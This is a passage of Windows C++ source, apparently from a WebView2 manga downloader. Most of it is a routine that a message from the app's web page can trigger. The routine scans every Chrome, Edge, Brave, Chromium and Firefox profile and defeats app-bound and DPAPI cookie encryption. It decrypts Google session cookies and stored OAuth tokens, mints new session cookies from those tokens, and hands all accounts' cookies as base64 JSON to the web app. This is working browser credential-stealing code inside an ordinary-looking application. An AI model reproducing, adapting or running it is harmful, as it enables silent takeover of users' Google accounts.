        MtPbBytes(acc, 1, (const unsigned char *)gaia.data(), gaia.size());
        MtPbBytes(acc, 2, (const unsigned char *)token.data(), token.size());
        MtPbBytes(acc, 3, (const unsigned char *)assertion.data(),
                  assertion.size());
        MtPbBytes(wrap, 1, acc.data(), acc.size());
        return "MultiOAuth " + MtB64UrlEnc(wrap.data(), wrap.size());
    };

    std::string resp;
    unsigned char sk[32] = {0}, pk[32] = {0};
    BOOL isBound = !bk.empty();
    if (!isBound) {
        if (!postWithRetry(buildHdrs("MultiBearer " + token + ":" + gaia), resp))
            return FALSE;
    } else {
        std::string r1;
        if (!postWithRetry(buildHdrs(buildMultiOAuth("DBSC_CHALLENGE_IF_REQUIRED")), r1))
            return FALSE;
        std::string ch = MtJsonStr(r1, "challenge", 0);
        if (ch.empty() || MtJsonStr(r1, "status", 0) != "RETRY")
            return FALSE;
        HCRYPTPROV hp = 0;
        if (CryptAcquireContextW(&hp, NULL, NULL, PROV_RSA_FULL,
                                 CRYPT_VERIFYCONTEXT)) {
            CryptGenRandom(hp, 32, sk);
            CryptReleaseContext(hp, 0);
        }
        static const unsigned char basePt[32] = {9};
        MtX25519(pk, sk, basePt);
        std::string assertion;
        if (!MtNcryptSignAssertion(bk, ch, pk, assertion))
            return FALSE;
        if (!postWithRetry(buildHdrs(buildMultiOAuth(assertion)), resp))
            return FALSE;
    }
    if (MtJsonStr(resp, "status", 0) != "OK")
        return FALSE;
    size_t cpos = resp.find("\"cookies\"");
    if (cpos == std::string::npos)
        return FALSE;
    size_t arr = resp.find('[', cpos);
    if (arr == std::string::npos)
        return FALSE;
    std::map<std::string, std::string> jar;
    size_t p = arr + 1;
    while (p < resp.size() && resp[p] != ']') {
        if (resp[p] == '{') {
            size_t endObj = resp.find('}', p);
            if (endObj == std::string::npos) break;
            std::string obj = resp.substr(p, endObj - p + 1);
            std::string nm = MtJsonStr(obj, "name", 0);
            std::string vl = MtJsonStr(obj, "value", 0);
            if (!nm.empty() && !vl.empty()) {
                if (isBound) {
                    std::string dec;
                    if (MtHpkeOpen(sk, pk, vl, dec) && MtCookieSafe(dec))
                        jar[nm] = dec;
                } else if (MtCookieSafe(vl)) {
                    jar[nm] = vl;
                }
            }
            p = endObj + 1;
            continue;
        }
        p++;
    }
    if (!jar.count("SAPISID") || !jar.count("__Secure-1PSID")
            || !jar.count("__Secure-3PSID"))
        return FALSE;
    cookieHeaderOut.clear();
    for (std::map<std::string, std::string>::const_iterator it = jar.begin();
            it != jar.end(); ++it) {
        if (!MtCookieSafe(it->first)) continue;
        if (!cookieHeaderOut.empty()) cookieHeaderOut += "; ";
        cookieHeaderOut += it->first + "=" + it->second;
    }
    return !cookieHeaderOut.empty();
}

static void MtAisScanWebData(const char *label, const std::wstring &userData,
                             const std::vector<std::vector<unsigned char>> &keys,
                             std::vector<MtAisAcc> &out,
                             std::set<std::wstring> &coveredProfs)
{
    if (keys.empty()) return;
    MtSqlite sql;
    if (!MtSqliteLoad(&sql)) return;
    wchar_t tmpdir[MAX_PATH + 4];
    if (GetTempPathW(MAX_PATH, tmpdir) == 0) {
        FreeLibrary(sql.mod);
        return;
    }
    std::string major = "135";
    std::string lv = MtReadFileW(userData + L"\\Last Version");
    if (!lv.empty()) {
        size_t dot = lv.find('.');
        if (dot != std::string::npos && dot > 0 && dot <= 4)
            major = lv.substr(0, dot);
    }
    std::string ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/" + major
        + ".0.0.0 Safari/537.36";

    std::wstring find = userData + L"\\*";
    WIN32_FIND_DATAW fd;
    ZeroMemory(&fd, sizeof(fd));
    HANDLE h = FindFirstFileW(find.c_str(), &fd);
    if (h == INVALID_HANDLE_VALUE) {
        FreeLibrary(sql.mod);
        return;
    }
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (!wcscmp(fd.cFileName, L".") || !wcscmp(fd.cFileName, L"..")) continue;
        std::wstring profDir = userData + L"\\" + fd.cFileName;
        std::wstring wd = profDir + L"\\Web Data";
        if (GetFileAttributesW(wd.c_str()) == INVALID_FILE_ATTRIBUTES) continue;
        std::map<std::string, std::string> emailByGaia;
        std::string acceptLang;
        MtAisParsePrefs(profDir, emailByGaia, acceptLang);
        std::wstring tmp = std::wstring(tmpdir) + L"\\mt_ais_wd_"
            + fd.cFileName + L".sqlite";
        if (!MtCopyFileShareW(wd, tmp)) continue;
        MtCopyFileShareW(wd + L"-wal", tmp + L"-wal");

        struct WdTok {
            std::string email;
            std::string gaia;
            std::string token;
            std::vector<unsigned char> bk;
        };
        std::vector<WdTok> toks;
        sqlite3 *con = NULL;
        std::string utf8tmp = MtUtf8FromWide(tmp);
        if (sql.open(utf8tmp.c_str(), &con) == MT_SQLITE_OK) {
            sqlite3_stmt *st = NULL;
            const char *q = "SELECT service, encrypted_token, binding_key "
                "FROM token_service WHERE service LIKE 'AccountId-%'";
            if (sql.prepare(con, q, -1, &st, NULL) == MT_SQLITE_OK) {
                while (sql.step(st) == MT_SQLITE_ROW) {
                    const unsigned char *sv = sql.coltext(st, 0);
                    const void *et = sql.colblob(st, 1);
                    int etLen = sql.colbytes(st, 1);
                    const void *bk = sql.colblob(st, 2);
                    int bkLen = sql.colbytes(st, 2);
                    if (!sv || !et || etLen <= 3 + 12 + 16) continue;
                    std::string svc((const char *)sv);
                    if (svc.compare(0, 10, "AccountId-") != 0) continue;
                    std::string gaia = svc.substr(10);
                    const unsigned char *d = (const unsigned char *)et;
                    if (memcmp(d, "v10", 3) != 0 && memcmp(d, "v11", 3) != 0
                            && memcmp(d, "v20", 3) != 0)
                        continue;
                    std::string decTok;
                    for (size_t ki = 0; ki < keys.size(); ki++) {
                        if (keys[ki].size() != 32) continue;
                        if (MtAesGcm(&keys[ki][0], d + 3, d + 15,
                                     etLen - 3 - 12 - 16, d + etLen - 16,
                                     decTok) && !decTok.empty())
                            break;
                        decTok.clear();
                    }
                    if (decTok.empty()) continue;
                    WdTok wt;
                    wt.gaia = gaia;
                    wt.token = decTok;
                    if (bk && bkLen > 0)
                        wt.bk.assign((const unsigned char *)bk,
                                     (const unsigned char *)bk + bkLen);
                    std::map<std::string, std::string>::const_iterator eit =
                        emailByGaia.find(gaia);
                    wt.email = (eit != emailByGaia.end())
                        ? eit->second : MtUtf8FromWide(std::wstring(fd.cFileName));
                    toks.push_back(wt);
                }
                sql.finalize(st);
            }
            sql.close(con);
        }
        DeleteFileW(tmp.c_str());
        DeleteFileW((tmp + L"-wal").c_str());
        for (size_t ti = 0; ti < toks.size(); ti++) {
            std::string hdr;
            if (MtMultiloginCookies(toks[ti].gaia, toks[ti].token,
                                    toks[ti].bk, ua, acceptLang, hdr)) {
                MtAisAcc acc;
                acc.label = std::string(label) + " — " + toks[ti].email;
                acc.cookie = hdr;
                out.push_back(acc);
                coveredProfs.insert(std::wstring(fd.cFileName));
            }
        }
    } while (FindNextFileW(h, &fd));
    FindClose(h);
    FreeLibrary(sql.mod);
}

static void MtAisScanChromium(const char *label, const std::wstring &userData,
                              std::vector<MtAisAcc> &out)
{
    std::string lsText = MtReadFileW(userData + L"\\Local State");
    if (lsText.empty())
        return;
    // کلیدها: اول app-bound (v20 — کروم ۱۲۷+)، بعد DPAPI (قدیمی)
    std::vector<std::vector<unsigned char>> keys;
    std::string abeKey = MtJsonStr(lsText, "app_bound_encrypted_key", 0);
    if (!abeKey.empty()) {
        std::vector<unsigned char> abeRaw;
        if (MtB64Dec(abeKey, abeRaw) && abeRaw.size() > 4
                && !memcmp(abeRaw.data(), "APPB", 4)) {
            std::vector<unsigned char> abe(abeRaw.begin() + 4, abeRaw.end());
            std::vector<unsigned char> k;
            if (MtAbeKey(label, abe, k) && k.size() >= 32)
                keys.push_back(std::vector<unsigned char>(
                    k.begin(), k.begin() + 32));
        }
    }
    std::string encKey = MtJsonStr(lsText, "encrypted_key", 0);
    if (!encKey.empty()) {
        std::vector<unsigned char> keyRaw, key;
        if (MtB64Dec(encKey, keyRaw)) {
            if (keyRaw.size() == 32) {
                keys.push_back(keyRaw);
            } else if (keyRaw.size() > 5
                       && !memcmp(keyRaw.data(), "DPAPI", 5)) {
                std::vector<unsigned char> blob(keyRaw.begin() + 5,
                                                 keyRaw.end());
                if (MtDpapi(blob, key) && key.size() == 32)
                    keys.push_back(key);
            }
        }
    }
    if (keys.empty())
        return;

    std::set<std::wstring> coveredProfs;
    MtAisScanWebData(label, userData, keys, out, coveredProfs);

    MtSqlite sql;
    if (!MtSqliteLoad(&sql))
        return;

    wchar_t tmpdir[MAX_PATH + 4];
    if (GetTempPathW(MAX_PATH, tmpdir) == 0) {
        FreeLibrary(sql.mod);
        return;
    }

    std::wstring find = userData + L"\\*";
    WIN32_FIND_DATAW fd;
    ZeroMemory(&fd, sizeof(fd));
    HANDLE h = FindFirstFileW(find.c_str(), &fd);
    if (h == INVALID_HANDLE_VALUE) {
        FreeLibrary(sql.mod);
        return;
    }
    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (!wcscmp(fd.cFileName, L".") || !wcscmp(fd.cFileName, L".."))
                continue;
            if (coveredProfs.count(std::wstring(fd.cFileName)))
                continue;
            std::wstring profDir = userData + L"\\" + fd.cFileName;
            std::wstring db = profDir + L"\\Network\\Cookies";
            if (GetFileAttributesW(db.c_str()) == INVALID_FILE_ATTRIBUTES)
                db = profDir + L"\\Cookies";
            if (GetFileAttributesW(db.c_str()) == INVALID_FILE_ATTRIBUTES)
                continue;
            std::wstring tmp = std::wstring(tmpdir) + L"\\mt_ais_ck_"
                    + fd.cFileName + L".sqlite";
            if (!MtCopyFileShareW(db, tmp))
                continue;
            MtCopyFileShareW(db + L"-wal", tmp + L"-wal");
            sqlite3 *con = NULL;
            std::string utf8tmp = MtUtf8FromWide(tmp);
            if (sql.open(utf8tmp.c_str(), &con) == MT_SQLITE_OK) {
                sqlite3_stmt *st = NULL;
                const char *q =
                    "SELECT host_key, name, encrypted_value, value "
                    "FROM cookies WHERE host_key LIKE '%.google.com' "
                    "OR host_key = 'google.com'";
                if (sql.prepare(con, q, -1, &st, NULL) == MT_SQLITE_OK) {
                    std::map<std::string, std::string> jar;
                    while (sql.step(st) == MT_SQLITE_ROW) {
                        const unsigned char *hk = sql.coltext(st, 0);
                        const unsigned char *nm = sql.coltext(st, 1);
                        const void *ev = sql.colblob(st, 2);
                        int evLen = sql.colbytes(st, 2);
                        const unsigned char *val = sql.coltext(st, 3);
                        std::string v;
                        if (val && val[0])
                            v = (const char *)val;
                        else if (ev && evLen > 3 + 12 + 16) {
                            const unsigned char *d =
                                    (const unsigned char *)ev;
                            BOOL isV20 = (memcmp(d, "v20", 3) == 0);
                            if (!memcmp(d, "v10", 3)
                                    || !memcmp(d, "v11", 3)
                                    || isV20) {
                                std::string dec;
                                for (size_t ki = 0;
                                        ki < keys.size(); ki++) {
                                    if (keys[ki].size() != 32)
                                        continue;
                                    if (MtAesGcm(&keys[ki][0], d + 3,
                                                 d + 15,
                                                 evLen - 3 - 12 - 16,
                                                 d + evLen - 16, dec)
                                            && !dec.empty()) {
                                        if (isV20 && dec.size() > 32) {
                                            if (hk && hk[0]) {
                                                unsigned char h256[32];
                                                if (MtSha256(hk, (ULONG)strlen((const char *)hk), h256)
                                                        && memcmp(dec.data(), h256, 32) == 0)
                                                    dec.erase(0, 32);
                                            } else {
                                                dec.erase(0, 32);
                                            }
                                        }
                                        break;
                                    }
                                    dec.clear();
                                }
                                if (!dec.empty())
                                    v = dec;
                            }
                        }
                        if (nm && nm[0] && !v.empty()
                                && MtCookieSafe(v))
                            jar[(const char *)nm] = v;
                    }
                    sql.finalize(st);
                    std::map<std::string, std::string>::const_iterator
                            itS = jar.find("SAPISID");
                    std::map<std::string, std::string>::const_iterator
                            itP = jar.find("__Secure-1PSID");
                    if (itS != jar.end() && itP != jar.end()
                            && jar.count("__Secure-3PSID")) {
                        std::string header;
                        std::map<std::string, std::string>::iterator it;
                        for (it = jar.begin(); it != jar.end(); ++it) {
                            if (!MtCookieSafe(it->first))
                                continue;
                            if (!header.empty())
                                header += "; ";
                            header += it->first;
                            header += "=";
                            header += it->second;
                        }
                        if (!header.empty()) {
                            std::string prefs = MtReadFileW(
                                    profDir + L"\\Preferences");
                            std::string email;
                            size_t ai = prefs.find("\"account_info\"");
                            if (ai != std::string::npos)
                                email = MtJsonStr(prefs, "email", ai);
                            std::string name = MtUtf8FromWide(
                                    std::wstring(fd.cFileName));
                            std::string lab = label;
                            lab += " - ";
                            lab += (!email.empty()
                                    && email.find('@') != std::string::npos)
                                    ? email : name;
                            MtAisAcc acc;
                            acc.label = lab;
                            acc.cookie = header;
                            out.push_back(acc);
                        }
                    }
                }
                sql.close(con);
            }
            DeleteFileW(tmp.c_str());
            DeleteFileW((tmp + L"-wal").c_str());
        }
    } while (FindNextFileW(h, &fd));
    FindClose(h);
    FreeLibrary(sql.mod);
}

static void MtAisScanFirefox(std::vector<MtAisAcc> &out)
{
    wchar_t appdata[MAX_PATH];
    if (!GetEnvironmentVariableW(L"APPDATA", appdata, MAX_PATH))
        return;
    std::wstring root = std::wstring(appdata) + L"\\Mozilla\\Firefox";
    std::string ini = MtReadFileW(root + L"\\profiles.ini");
    if (ini.empty())
        return;
    MtSqlite sql;
    if (!MtSqliteLoad(&sql))
        return;
    wchar_t tmpdir[MAX_PATH + 4];
    if (GetTempPathW(MAX_PATH, tmpdir) == 0) {
        FreeLibrary(sql.mod);
        return;
    }
    size_t pos = 0;
    int n = 0;
    while (n < 24) {
        size_t s = ini.find("[Profile", pos);
        if (s == std::string::npos)
            break;
        pos = s + 8;
        n++;
        size_t e = ini.find('[', s + 8);
        std::string sec = (e == std::string::npos)
                ? ini.substr(s) : ini.substr(s, e - s);
        size_t pPath = sec.find("Path=");
        if (pPath == std::string::npos)
            continue;
        std::string path;
        size_t le = sec.find('\n', pPath);
        path = sec.substr(pPath + 5,
                          (le == std::string::npos
                           ? sec.size() : le) - (pPath + 5));
        while (!path.empty() && (path[path.size() - 1] == '\r'
                                 || path[path.size() - 1] == '\n'
                                 || path[path.size() - 1] == ' '))
            path.erase(path.size() - 1);
        if (path.empty())
            continue;
        int rel = (sec.find("IsRelative=0") == std::string::npos) ? 1 : 0;
        std::wstring pdir;
        {
            std::wstring wpath((path.size() + 1) * 4, L' ');
            int wlen = MultiByteToWideChar(CP_UTF8, 0, path.c_str(),
                                           (int)path.size(),
                                           &wpath[0], (int)wpath.size());
            if (wlen <= 0)
                continue;
            wpath.resize((size_t)wlen);
            pdir = rel ? (root + L"\\" + wpath) : wpath;
        }
        std::wstring db = pdir + L"\\cookies.sqlite";
        if (GetFileAttributesW(db.c_str()) == INVALID_FILE_ATTRIBUTES)
            continue;
        wchar_t tag[32];
        swprintf(tag, 32, L"mt_ais_ff_%d.sqlite", n);
        std::wstring tmp = std::wstring(tmpdir) + L"\\" + tag;
        if (!MtCopyFileShareW(db, tmp))
            continue;
        MtCopyFileShareW(db + L"-wal", tmp + L"-wal");
        sqlite3 *con = NULL;
        std::string utf8tmp = MtUtf8FromWide(tmp);
        if (sql.open(utf8tmp.c_str(), &con) == MT_SQLITE_OK) {
            sqlite3_stmt *st = NULL;
            const char *q = "SELECT name, value FROM moz_cookies "
                            "WHERE host LIKE '%.google.com'";
            if (sql.prepare(con, q, -1, &st, NULL) == MT_SQLITE_OK) {
                std::map<std::string, std::string> jar;
                while (sql.step(st) == MT_SQLITE_ROW) {
                    const unsigned char *nm = sql.coltext(st, 0);
                    const unsigned char *vl = sql.coltext(st, 1);
                    if (nm && nm[0] && vl && vl[0] && MtCookieSafe(
                            std::string((const char *)vl)))
                        jar[(const char *)nm] = (const char *)vl;
                }
                sql.finalize(st);
                if (jar.count("SAPISID")
                        && jar.count("__Secure-1PSID")
                        && jar.count("__Secure-3PSID")) {
                    std::string header;
                    std::map<std::string, std::string>::iterator it;
                    for (it = jar.begin(); it != jar.end(); ++it) {
                        if (!header.empty())
                            header += "; ";
                        header += it->first;
                        header += "=";
                        header += it->second;
                    }
                    MtAisAcc acc;
                    acc.label = "Firefox";
                    acc.cookie = header;
                    out.push_back(acc);
                }
            }
            sql.close(con);
        }
        DeleteFileW(tmp.c_str());
        DeleteFileW((tmp + L"-wal").c_str());
    }
    FreeLibrary(sql.mod);
}

static DWORD WINAPI MtAisScanThread(LPVOID param)
{
    (void)param;
    std::wstring replyB64;
    try {
        std::vector<MtAisAcc> accs;
        wchar_t local[MAX_PATH];
        if (GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH)) {
            std::wstring base(local);
            MtAisScanChromium("Chrome", base + L"\\Google\\Chrome\\User Data",
                               accs);
            MtAisScanChromium("Edge",
                              base + L"\\Microsoft\\Edge\\User Data", accs);
            MtAisScanChromium("Brave",
                              base + L"\\BraveSoftware\\Brave-Browser\\User Data",
                              accs);
            MtAisScanChromium("Chromium", base + L"\\Chromium\\User Data",
                              accs);
        }
        MtAisScanFirefox(accs);
        std::set<std::string> seen;
        std::vector<MtAisAcc> uniq;
        for (size_t i = 0; i < accs.size(); i++) {
            if (seen.count(accs[i].cookie))
                continue;
            seen.insert(accs[i].cookie);
            uniq.push_back(accs[i]);
        }
        char lb[96];
        sprintf(lb, "ais: system scan -> %u accounts",
                (unsigned)uniq.size());
        MtLog(lb);
        if (!uniq.empty()) {
            std::string json = "{\"v\":3,\"accounts\":[";
            for (size_t i = 0; i < uniq.size(); i++) {
                if (i)
                    json += ",";
                json += "{\"email\":\"";
                json += MtJsonEsc(uniq[i].label);
                json += "\",\"authuser\":0,\"cookies\":\"";
                json += MtJsonEsc(uniq[i].cookie);
                json += "\"}";
            }
            json += "]}";
            replyB64 = MtWideFromAscii(MtBase64(json));
        }
    } catch (...) {
        replyB64.clear();
    }
    EnterCriticalSection(&g_aisCs);
    g_aisReplyB64 = replyB64;
    LeaveCriticalSection(&g_aisCs);
    InterlockedExchange(&g_aisScanning, 0);
    if (g_hwnd != NULL)
        PostMessage(g_hwnd, WM_APP_AIS_REPLY, 0, 0);
    return 0;
}

static void MtAisSystemScan(void)
{
    if (InterlockedCompareExchange(&g_aisScanning, 1, 0) != 0)
        return;
    HANDLE th = CreateThread(NULL, 0, MtAisScanThread, NULL, 0, NULL);
    if (th != NULL) {
        CloseHandle(th);
    } else {
        InterlockedExchange(&g_aisScanning, 0);
        MtAisSendCookies();
    }
}

HRESULT MtAisMsgHandler::Impl(
        ICoreWebView2 *sender,
        ICoreWebView2WebMessageReceivedEventArgs *args) {
    (void)sender;
    try {
        if (args == NULL)
            return S_OK;
        LPWSTR msg = NULL;
        if (FAILED(args->TryGetWebMessageAsString(&msg)) || msg == NULL)
            return S_OK;
        std::wstring m(msg);
        CoTaskMemFree(msg);
        if (m.compare(0, 5, L"MTUP ") == 0) {
            int ok = _wtoi(m.c_str() + 5);
            wchar_t sb[64];
            swprintf(sb, 64, L"\u2B06 %d/%d", ok, g_dlOk);
            if (g_lblStatus != NULL)
                SetWindowTextW(g_lblStatus, sb);
            PostMessage(g_hwnd, WM_APP_UP_POLL, (WPARAM)ok, (LPARAM)g_dlOk);
            return S_OK;
        }
        if (m == L"MTFAB 1" || m == L"MTFAB 0") {
            g_overlayHidden = (m == L"MTFAB 1");
            if (g_btnGlobe != NULL)
                ShowWindow(g_btnGlobe, MtGlobeAllowed() ? SW_SHOW : SW_HIDE);
            return S_OK;
        }
        if (m.compare(0, 7, L"MTSITE ") == 0) {
            std::wstring u = m.substr(7);
            while (!u.empty() && (u.front() == L' ' || u.front() == L'\t')) u.erase(0, 1);
            while (!u.empty() && (u.back() == L' ' || u.back() == L'\r' || u.back() == L'\n')) u.pop_back();
            if ((_wcsnicmp(u.c_str(), L"https://", 8) == 0 || _wcsnicmp(u.c_str(), L"http://", 7) == 0)
                    && u.size() <= 4096 && u.find_first_of(L"\r\n\t ") == std::wstring::npos) {
                MtOpenBrowserUrl(u);
            }
            return S_OK;
        }
        if (m == L"MTAIS_GET") {
            MtAisSendCookies();
            return S_OK;
        }
        if (m == L"MTAIS_SYS") {
            MtAisSystemScan();
            return S_OK;
        }
        if (m == L"MTAIS_LOGIN") {
            MtAisOpenLogin();
            return S_OK;
        }
    } catch (...) {
    }
    return S_OK;
}

HRESULT MtAisCookieHandler::Impl(
        HRESULT errorCode, ICoreWebView2CookieList *view) {
    try {
        if (FAILED(errorCode) || view == NULL || g_webApp == NULL) {
            char lb[96];
            sprintf(lb, "ais: cookies failed hr=%08lX",
                    (unsigned long)errorCode);
            MtLog(lb);
            MtAisCloudReply(L"");
            return S_OK;
        }
        UINT32 count = 0;
        if (FAILED(view->get_Count(&count))) {
            MtAisCloudReply(L"");
            return S_OK;
        }
        std::wstring cookieLine;
        BOOL hasSapisid = FALSE;
        BOOL has1Psid = FALSE;
        for (UINT32 i = 0; i < count; i++) {
            ICoreWebView2Cookie *ck = NULL;
            if (FAILED(view->GetValueAtIndex(i, &ck)) || ck == NULL)
                continue;
            LPWSTR nm = NULL;
            LPWSTR vl = NULL;
            if (SUCCEEDED(ck->get_Name(&nm)) && nm != NULL
                    && SUCCEEDED(ck->get_Value(&vl)) && vl != NULL) {
                std::wstring n(nm);
                std::wstring v(vl);
                if (!n.empty() && !v.empty()
                        && n.find(L'"') == std::wstring::npos
                        && n.find(L'\\') == std::wstring::npos
                        && n.find(L';') == std::wstring::npos
                        && v.find(L'"') == std::wstring::npos
                        && v.find(L'\\') == std::wstring::npos
                        && v.find(L';') == std::wstring::npos) {
                    if (n == L"SAPISID")
                        hasSapisid = TRUE;
                    if (n == L"__Secure-1PSID")
                        has1Psid = TRUE;
                    if (!cookieLine.empty())
                        cookieLine += L"; ";
                    cookieLine += n;
                    cookieLine += L"=";
                    cookieLine += v;
                }
            }
            if (vl != NULL)
                CoTaskMemFree(vl);
            if (nm != NULL)
                CoTaskMemFree(nm);
            ck->Release();
        }
        if (!hasSapisid || !has1Psid) {
            MtLog("ais: no google session cookies");
            MtAisCloudReply(L"");
            return S_OK;
        }
        std::string json =
            "{\"v\":3,\"accounts\":[{\"email\":\"\","
            "\"authuser\":0,\"cookies\":\"";
        json += MtUtf8FromWide(cookieLine);
        json += "\"}]}";
        std::wstring b64 = MtWideFromAscii(MtBase64(json));
        char lb[96];
        sprintf(lb, "ais: delivering %u cookies", (unsigned)count);
        MtLog(lb);
        MtAisCloudReply(b64);
    } catch (...) {
        MtAisCloudReply(L"");
    }
    return S_OK;
}

HRESULT MtNavStartHandler::NavStartImpl(
        ICoreWebView2 *sender, ICoreWebView2NavigationStartingEventArgs *args) {
    // بلاکِ اسکیم‌های غیر-HTTP (مثل bilicomic:// بیلی‌بیلی) — وگرنه WebView2
    // صفحهٔ خطا نشان میدهد و کاربر گیر میکند
    LPWSTR uri = NULL;
    if (SUCCEEDED(args->get_Uri(&uri)) && uri != NULL) {
        BOOL httpOk = _wcsnicmp(uri, L"http://", 7) == 0 ||
                      _wcsnicmp(uri, L"https://", 8) == 0 ||
                      _wcsnicmp(uri, L"about:", 6) == 0 ||
                      _wcsnicmp(uri, L"data:", 5) == 0 ||
                      _wcsnicmp(uri, L"blob:", 5) == 0 ||
                      _wcsnicmp(uri, L"file:", 5) == 0;
        CoTaskMemFree(uri);
        if (!httpOk) {
            args->put_Cancel(TRUE);
            return S_OK;
        }
    }
    (void)sender;
    g_loading = TRUE;
    g_progress = 8;
    g_doneTicks = 0;
    SetTimer(g_hwnd, TIMER_PROGRESS, 40, NULL);
    if (g_hwndBr != NULL)
        InvalidateRect(g_hwndBr, NULL, FALSE);
    return S_OK;
}

HRESULT MtNavDoneHandler::NavDoneImpl(
        ICoreWebView2 *sender, ICoreWebView2NavigationCompletedEventArgs *args) {
    (void)args;
    g_loading = FALSE;
    g_progress = 100;
    g_doneTicks = 8;
    if (g_hwndBr != NULL)
        InvalidateRect(g_hwndBr, NULL, FALSE);
    if (sender == g_webBr)
        Wv2Recount();
    return S_OK;
}

HRESULT MtSrcChangedHandler::SrcChangedImpl(
        ICoreWebView2 *sender, ICoreWebView2SourceChangedEventArgs *args) {
    (void)args;
    if (sender == g_webBr && sender != NULL) {
        LPWSTR uri = NULL;
        if (SUCCEEDED(sender->get_Source(&uri)) && uri != NULL) {
            SetWindowTextW(g_editUrl, uri);
            g_lastSite = uri;
            CoTaskMemFree(uri);
        }
    }
    return S_OK;
}

static void Wv2Recount(void) {
    if (g_webBr == NULL)
        return;
    g_webBr->ExecuteScript(MT_COLLECT_JS, &g_execCount);
}

struct MtCtlHandler : MtHandlerBase<ICoreWebView2CreateCoreWebView2ControllerCompletedHandler> {
    BOOL browser;
    explicit MtCtlHandler(BOOL b) : browser(b) {}
    virtual HRESULT STDMETHODCALLTYPE Invoke(HRESULT errorCode,
                                             ICoreWebView2Controller *controller) {
#if MT_HAS_SEH
        __try {
            return InvokeImpl(errorCode, controller);
        } __except (MtSehLog(browser ? "ctl(br)" : "ctl(app)",
                             GetExceptionInformation())) {
            return S_OK;
        }
#else
        return InvokeImpl(errorCode, controller);
#endif
    }
    HRESULT InvokeImpl(HRESULT errorCode,
                       ICoreWebView2Controller *controller) {
        if (FAILED(errorCode) || controller == NULL) {
            char lb[96];
            sprintf(lb, "controller(%s) failed hr=%08lX",
                    browser ? "browser" : "app", (unsigned long)errorCode);
            MtLog(lb);
            if (!browser) {
                g_failMode = TRUE;
            } else {
                g_brPending = FALSE;
                g_aisLoginPending = FALSE;
            }
            if (browser)
                LayoutBrowser();
            else
                LayoutApp();
            return S_OK;
        }
        controller->AddRef();
        ICoreWebView2 *wv = NULL;
        HRESULT hr = controller->get_CoreWebView2(&wv);
        MtLogHr(browser ? "br: get_CoreWebView2" : "app: get_CoreWebView2", hr);
        if (FAILED(hr) || wv == NULL) {
            if (!browser)
                g_failMode = TRUE;
            else {
                g_brPending = FALSE;
                g_aisLoginPending = FALSE;
            }
            if (browser)
                LayoutBrowser();
            else
                LayoutApp();
            return S_OK;
        }
        if (browser) {
            g_brCtl = controller;
            g_webBr = wv;
            wv->add_NavigationStarting(&g_navStartHandler, &g_evTokBrNav);
            wv->add_NavigationCompleted(&g_navDoneHandler, &g_evTokBrDone);
            wv->add_SourceChanged(&g_srcHandler, &g_evTokBrSrc);
            wv->AddScriptToExecuteOnDocumentCreated(MT_DOC_START_JS,
                                                    &g_noopScript);
            wv->AddScriptToExecuteOnDocumentCreated(MT_CHAPTER_JS, &g_noopScript);
            wv->add_WebMessageReceived(&g_msgHandler, &g_evTokMsg);
            ICoreWebView2_2 *wv2 = NULL;
            if (SUCCEEDED(wv->QueryInterface(__uuidof(ICoreWebView2_2),
                                             (void **)&wv2))
                    && wv2 != NULL) {
                HRESULT hrF = wv2->AddWebResourceRequestedFilter(
                    L"*", COREWEBVIEW2_WEB_RESOURCE_CONTEXT_ALL);
                MtLogHr("resReq filter", hrF);
                if (SUCCEEDED(hrF))
                    wv2->add_WebResourceRequested(&g_resReqHandler,
                                                  &g_evTokResReq);
                wv2->Release();
            } else {
                MtLog("ICoreWebView2_2 not available");
            }
            MtLog("br webview created");
            PostMessage(g_hwnd, WM_APP_BRREADY, 0, 0);
            return S_OK;
        }
        g_appCtl = controller;
        g_webApp = wv;
        wv->AddScriptToExecuteOnDocumentCreated(MT_PRELOAD_JS,
                                                &g_noopScript);
        wv->AddScriptToExecuteOnDocumentCreated(MT_AIS_PRELOAD_JS,
                                                &g_noopScript);
        wv->add_WebMessageReceived(&g_aisMsgHandler, &g_evTokAisMsg);
        wv->add_NavigationStarting(&g_navStartHandler, &g_evTokAppNav);
        wv->add_NavigationCompleted(&g_navDoneHandler, &g_evTokAppDone);
        wv->Navigate(APP_URL);
        MtLog("app webview created — navigating");
        LayoutApp();
        if (g_smokeBrowser)
            SetTimer(g_hwnd, TIMER_SMOKE_BR, 8000, NULL);
        return S_OK;
    }
    EventRegistrationToken g_evTokAppNav, g_evTokAppDone;
    EventRegistrationToken g_evTokBrNav, g_evTokBrDone, g_evTokBrSrc;
};

static MtCtlHandler g_ctlApp(FALSE);
static MtCtlHandler g_ctlBr(TRUE);

static void MtOpenBrowserUi(void) {
    if (g_hwndBr != NULL && g_webBr != NULL) {
        MtShowBrowser();
        return;
    }
    if (g_brPending)
        return;
    if (g_env == NULL || g_hwnd == NULL)
        return;
    if (g_hwndBr == NULL) {
        int sw = GetSystemMetrics(SM_CXSCREEN);
        int sh = GetSystemMetrics(SM_CYSCREEN);
        int ww = sw < 1120 ? (sw > 40 ? sw - 40 : sw) : 1080;
        int wh = sh < 800 ? (sh > 80 ? sh - 80 : sh) : 720;
        int x = sw > ww ? (sw - ww) / 2 : 0;
        int y = sh > wh ? (sh - wh) / 2 : 0;
        g_hwndBr = CreateWindowExW(0, L"MangaCloudBrWnd",
            L"\u0645\u0631\u0648\u0631\u06AF\u0631 \u062F\u0627\u062E\u0644\u06CC"
            L" \u2014 \u0627\u0633\u062A\u062E\u0631\u0627\u062C \u0639\u06A9\u0633"
            L" \u0645\u0627\u0646\u0647\u0648\u0627",
            WS_OVERLAPPEDWINDOW, x, y, ww, wh,
            g_hwnd, NULL, g_hInst, NULL);
        if (g_hwndBr == NULL) {
            MtLog("browser window create failed");
            return;
        }
        MtDarkTitleBar(g_hwndBr);
        LayoutBrowser();
    }
    g_brPending = TRUE;
    if (!g_sitePendingUrl.empty()) {
        g_brTarget = g_sitePendingUrl;
        g_sitePendingUrl.clear();
    } else if (g_webApp != NULL && !g_aisLoginPending) {
        g_brTarget.clear();
        g_webApp->ExecuteScript(MT_GETFIELD_JS, &g_execGetUrl);
    } else if (g_aisLoginPending) {
        g_brTarget = MT_AIS_URL;
    } else {
